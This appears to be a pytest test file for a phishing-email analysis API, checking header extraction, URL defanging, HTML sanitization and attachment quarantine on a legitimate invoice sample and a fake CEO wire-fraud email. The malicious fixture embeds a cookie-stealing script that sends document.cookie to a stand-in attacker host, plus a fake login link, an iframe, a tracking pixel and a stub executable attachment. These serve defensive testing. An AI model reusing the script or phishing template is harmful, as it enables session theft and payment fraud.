"""
Automated Tests for Automatic .eml Content Extraction & End-to-End Inspection.
Verifies extraction of:
- Subject, Sender, Recipient, Date, Reply-To
- Plain text body & Sanitized HTML body
- Email headers
- Defanged URLs
- Non-executable attachment metadata
From both legitimate and malicious-looking .eml samples.
"""
import io
import os
import sys
from email.message import EmailMessage

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from app import app
from database import init_db

client = TestClient(app)


@pytest.fixture(autouse=True)
def setup_db():
    init_db()


def _create_legit_eml() -> bytes:
    msg = EmailMessage()
    msg["From"] = "GitHub Billing <billing@github.com>"
    msg["To"] = "engineering@company.com"
    msg["Cc"] = "finance@company.com"
    msg["Reply-To"] = "support@github.com"
    msg["Date"] = "Mon, 07 Dec 2026 10:15:00 +0000"
    msg["Subject"] = "Your GitHub Enterprise Monthly Invoice #GH-90210"
    msg["DKIM-Signature"] = "PASS"
    msg["Authentication-Results"] = "spf=pass dkim=pass dmarc=pass"
    msg.set_content(
        "Hello team,\n\nYour monthly GitHub Enterprise invoice for $240.00 is ready. "
        "Review billing details at https://github.com/settings/billing.\n\nThanks!"
    )
    msg.add_alternative(
        "<html><body><p>Hello team,</p><p>Your monthly invoice for <b>$240.00</b> is ready. "
        "<a href='https://github.com/settings/billing'>Billing Portal</a></p></body></html>",
        subtype="html",
    )
    msg.add_attachment(
        b"Invoice summary\nTotal: $240.00\nStatus: Paid\n",
        maintype="text",
        subtype="plain",
        filename="invoice_summary.txt",
    )
    return msg.as_bytes()


def _create_malicious_eml() -> bytes:
    msg = EmailMessage()
    msg["From"] = "CEO Executive Office <ceo-urgent@spoofed-payroll-sec.xyz>"
    msg["To"] = "payroll@company.com"
    msg["Reply-To"] = "wire-desk@evil-drop.xyz"
    msg["Date"] = "Mon, 07 Dec 2026 11:00:00 +0000"
    msg["Subject"] = "URGENT: Immediate Wire Transfer $49,500 Required Today"
    msg["DKIM-Signature"] = "NONE"
    msg["Authentication-Results"] = "spf=fail dmarc=fail"
    msg["X-Mailer"] = "PhishKit-v4"
    msg.set_content(
        "Please execute an immediate wire payment of $49,500.00 before 12:00 PM today. "
        "Confirm banking credentials here: http://login-verify-session-billing.xyz/auth"
    )
    msg.add_alternative(
        """
        <html><body>
          <p>Urgent executive transfer required.</p>
          <script>fetch('http://evil.xyz/steal?cookie=' + document.cookie);</script>
          <iframe src="https://evil-portal.xyz/login"></iframe>
          <img src="https://tracker.evil-portal.xyz/open.gif" width="1" height="1" />
          <a href="https://login-verify-session-billing.xyz/confirm">Confirm Wire Now</a>
        </body></html>
        """,
        subtype="html",
    )
    msg.add_attachment(
        b"MZ\x90\x00\x03\x00\x00\x00FAKE_PAYLOAD",
        maintype="application",
        subtype="octet-stream",
        filename="wire_details.exe",
    )
    return msg.as_bytes()


def test_legitimate_eml_auto_extraction_and_analysis():
    eml_bytes = _create_legit_eml()

    # 1. Pre-analysis safe extraction endpoint (/extract/eml)
    ext_res = client.post("/extract/eml", files={"file": ("github_invoice.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert ext_res.status_code == 200
    ext_data = ext_res.json()
    em = ext_data["extracted_email"]

    assert em["subject"] == "Your GitHub Enterprise Monthly Invoice #GH-90210"
    assert "billing@github.com" in em["sender"]
    assert "engineering@company.com" in em["recipient"]
    assert "finance@company.com" in em["recipient"]
    assert em["reply_to"] == "support@github.com"
    assert "monthly GitHub Enterprise invoice" in em["plain_body"]
    assert em["has_html_body"] is True
    assert "Billing Portal" in (em["html_body_sanitized"] or "")
    assert len(em["headers"]) >= 6
    assert any(h["name"].lower() == "subject" for h in em["headers"])
    assert any("hxxps://github[.]com/settings/billing" in u for u in em["urls"])
    assert len(em["attachments"]) == 1
    assert em["attachments"][0]["filename"] == "invoice_summary.txt"
    assert em["attachments"][0]["is_suspicious"] is False
    assert em["attachments"][0]["executed"] is False

    # 2. Full ML + Forensic analysis via /predict/file without manual subject/body
    pred_res = client.post("/predict/file", files={"file": ("github_invoice.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert pred_res.status_code == 200
    body = pred_res.json()

    assert body["risk_level"] == "Low"
    assert body["verdict"] == "LIKELY LEGITIMATE"
    assert body["dkim"] == "PASS"
    assert body["spf"] == "PASS"
    assert body["extracted_email"] is not None
    assert body["extracted_email"]["subject"] == "Your GitHub Enterprise Monthly Invoice #GH-90210"

    # 3. Verify extracted_email persists in scan history
    hist_res = client.get(f"/history/{body['scan_id']}")
    assert hist_res.status_code == 200
    assert hist_res.json()["extracted_email"]["sender"] == em["sender"]


def test_malicious_eml_auto_extraction_and_threat_detection():
    eml_bytes = _create_malicious_eml()

    r = client.post("/predict/file", files={"file": ("ceo_wire.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()

    assert body["risk_level"] == "Critical"
    assert body["verdict"] == "CRITICAL PHISHING THREAT"
    assert body["dkim"] == "NONE"
    assert body["spf"] == "FAIL"
    assert body["suspicious_links"] >= 1
    assert body["blocked_remote_resources"] >= 1

    em = body["extracted_email"]
    assert em["subject"] == "URGENT: Immediate Wire Transfer $49,500 Required Today"
    assert "spoofed-payroll-sec.xyz" in em["sender"]
    assert "payroll@company.com" in em["recipient"]
    assert "wire-desk@evil-drop.xyz" in em["reply_to"]
    assert "wire payment" in em["plain_body"].lower()
    assert "http://" not in em["plain_body"]
    assert "hxxp://" in em["plain_body"]

    # HTML must be sanitized (no script, iframe, img, or fetch)
    html_clean = (em["html_body_sanitized"] or "").lower()
    assert "<script" not in html_clean
    assert "<iframe" not in html_clean
    assert "<img" not in html_clean
    assert "document.cookie" not in html_clean
    assert "remote img blocked" in html_clean

    # Headers extracted & defanged
    header_names = {h["name"].lower() for h in em["headers"]}
    assert {"from", "to", "subject", "reply-to", "x-mailer"}.issubset(header_names)

    # URLs extracted and defanged
    assert any("hxxp://login-verify-session-billing[.]xyz/auth" in u for u in em["urls"])
    assert all(not u.startswith(("http://", "https://")) for u in em["urls"])

    # Malicious attachment quarantined & never executed
    assert len(em["attachments"]) == 1
    att = em["attachments"][0]
    assert att["filename"] == "wire_details.exe"
    assert att["is_suspicious"] is True
    assert att["executed"] is False
    assert att["quarantined_in_memory"] is True


def test_html_only_eml_extracts_plain_body_fallback_for_ml():
    msg = EmailMessage()
    msg["From"] = "Alert <alert@verify-billing-portal.xyz>"
    msg["To"] = "user@company.com"
    msg["Subject"] = "URGENT: Account Suspended"
    msg["DKIM-Signature"] = "NONE"
    msg.set_content(
        "<html><body><p>Your account is suspended. Wire $5,000 immediately to "
        "http://verify-billing-portal.xyz/pay</p><script>alert('xss')</script></body></html>",
        subtype="html",
    )

    r = client.post("/analyze/file", files={"file": ("html_only.eml", io.BytesIO(msg.as_bytes()), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()
    em = body["extracted_email"]
    assert "Your account is suspended" in em["plain_body"]
    assert "<script" not in (em["html_body_sanitized"] or "").lower()
    assert body["risk_level"] in ("Critical", "Elevated")


def test_manual_structured_analysis_preserved():
    r = client.post("/predict", json={
        "subject": "Weekly Engineering Standup Notes",
        "body": "Hi team, attached are the sprint planning notes for Tuesday.",
    })
    assert r.status_code == 200
    body = r.json()
    assert body["extracted_email"]["source_type"] == "manual"
    assert body["extracted_email"]["subject"] == "Weekly Engineering Standup Notes"
    assert "sprint planning notes" in body["extracted_email"]["plain_body"]
